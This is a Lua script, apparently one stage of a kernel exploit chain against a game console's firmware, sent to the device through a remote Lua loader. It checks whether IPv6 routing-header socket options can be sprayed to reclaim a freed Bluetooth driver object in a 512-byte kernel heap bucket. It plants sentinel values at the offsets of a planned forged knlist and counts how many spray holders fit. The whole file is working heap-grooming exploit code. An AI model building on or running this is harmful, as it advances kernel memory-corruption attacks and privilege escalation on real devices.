-- BT FIRE — STAGE B.0: reclaim-carrier reachability. Can the GAME process create AF_INET6 sockets and
-- store a persistent IPV6_RTHDR option of 512-bucket size with fully-controlled content? This is the
-- reclaim spray for the bt softc (416B -> 512 UMA bucket). RTHDR L=(ip6r_len+1)*8; ip6r_len=52 -> L=424
-- (in [255,510] = 512 bucket). Validation: buf[1]=ip6r_len(even,!=0), buf[2]=type=0, buf[3]=segleft=len/2;
-- offsets >=8 verbatim. Our forged knlist will later sit at softc offsets 0x28(kl_lock)/0x30/0x48 — all
-- inside the verbatim region. Here we just PROVE the store path works + is persistent. NON-DESTRUCTIVE.
-- Run: python3 ../remote_lua_loader/payloads/send_lua.py 192.168.48.93 9026 btfire_b0_rthdr.lua
syscall.resolve({ getpid = 20, socket = 97, setsockopt = 105, getsockopt = 118, close = 6 })

local AF_INET6 = 0x1c
local SOCK_DGRAM, SOCK_RAW = 2, 3
local IPPROTO_IPV6 = 41
local IPV6_RTHDR = 51
local IP6R_LEN = 52                 -- -> L = 424 (512 bucket)
local L = (IP6R_LEN + 1) * 8

local function num(x) if type(x)=="number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end
local function hx(v) return string.format("0x%x", v) end

-- build a valid forged RTHDR buffer; mark the knlist slots with recognizable sentinels
local function build(buf)
  for i=0,L-1,8 do memory.write_qword(buf+i,0) end
  memory.write_byte(buf+0, 0)            -- ip6r_nxt
  memory.write_byte(buf+1, IP6R_LEN)     -- ip6r_len (even, !=0)
  memory.write_byte(buf+2, 0)            -- ip6r_type = 0
  memory.write_byte(buf+3, 26)           -- ip6r_segleft = len/2 (52/2)
  -- sentinels where the forged knlist will go (softc-relative offsets)
  memory.write_qword(buf+0x20, uint64("0x4141414141414141")) -- kl_list
  memory.write_qword(buf+0x28, uint64("0x4c4f434b4c4f434b")) -- kl_lock  "LOCKLOCK"
  memory.write_qword(buf+0x30, uint64("0x554e4c4b554e4c4b")) -- kl_unlock
  memory.write_qword(buf+0x48, uint64("0x4152474152474152")) -- kl_lockarg
end

function main()
  print("[B0] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION) .. " L=" .. L)

  -- family/type reachability
  local s = num(syscall.socket(AF_INET6, SOCK_DGRAM, 0))
  if not (s >= 0 and s < 0x10000) then
    print("[B0] socket(AF_INET6,DGRAM) failed err=" .. errstr() .. " — trying RAW")
    s = num(syscall.socket(AF_INET6, SOCK_RAW, 0))
  end
  if not (s >= 0 and s < 0x10000) then
    print("[B0] AF_INET6 socket UNREACHABLE err=" .. errstr() .. " -> reclaim must use ioctl-spray (mech 3)"); return
  end
  print("[B0] AF_INET6 socket ok fd=" .. s)

  local buf = memory.alloc(L); build(buf)
  local r = num(syscall.setsockopt(s, IPPROTO_IPV6, IPV6_RTHDR, buf, L))
  print(string.format("[B0] setsockopt(IPV6_RTHDR, L=%d) ret=%d err=%s", L, r, errstr()))
  if r ~= 0 then
    print("[B0] RTHDR store REJECTED -> reclaim must use ioctl-spray (mech 3)"); syscall.close(s); return
  end

  -- confirm persistence/read-back
  local outbuf = memory.alloc(L + 16)
  local outlen = memory.alloc(4); memory.write_dword(outlen, L + 16)
  local g = num(syscall.getsockopt(s, IPPROTO_IPV6, IPV6_RTHDR, outbuf, outlen))
  local ol = num(memory.read_dword(outlen))
  print(string.format("[B0] getsockopt readback ret=%d len=%d  off0x28=%s off0x48=%s",
    g, ol, hx(num(memory.read_dword(outbuf+0x28))), hx(num(memory.read_dword(outbuf+0x48)))))

  -- spray test: how many AF_INET6+RTHDR holders can we stand up (grooming capacity)?
  local n, fds = 0, {}
  for i=1,200 do
    local f = num(syscall.socket(AF_INET6, SOCK_DGRAM, 0))
    if not (f >= 0 and f < 0x10000) then break end
    if num(syscall.setsockopt(f, IPPROTO_IPV6, IPV6_RTHDR, buf, L)) ~= 0 then syscall.close(f); break end
    fds[#fds+1] = f; n = n + 1
  end
  print("[B0] spray capacity: " .. n .. " resident RTHDR holders stood up")
  for _,f in ipairs(fds) do syscall.close(f) end
  syscall.close(s)
  print("[B0] done — reclaim carrier " .. (r==0 and "REACHABLE (RTHDR persistent spray usable)" or "needs fallback"))
end
main()
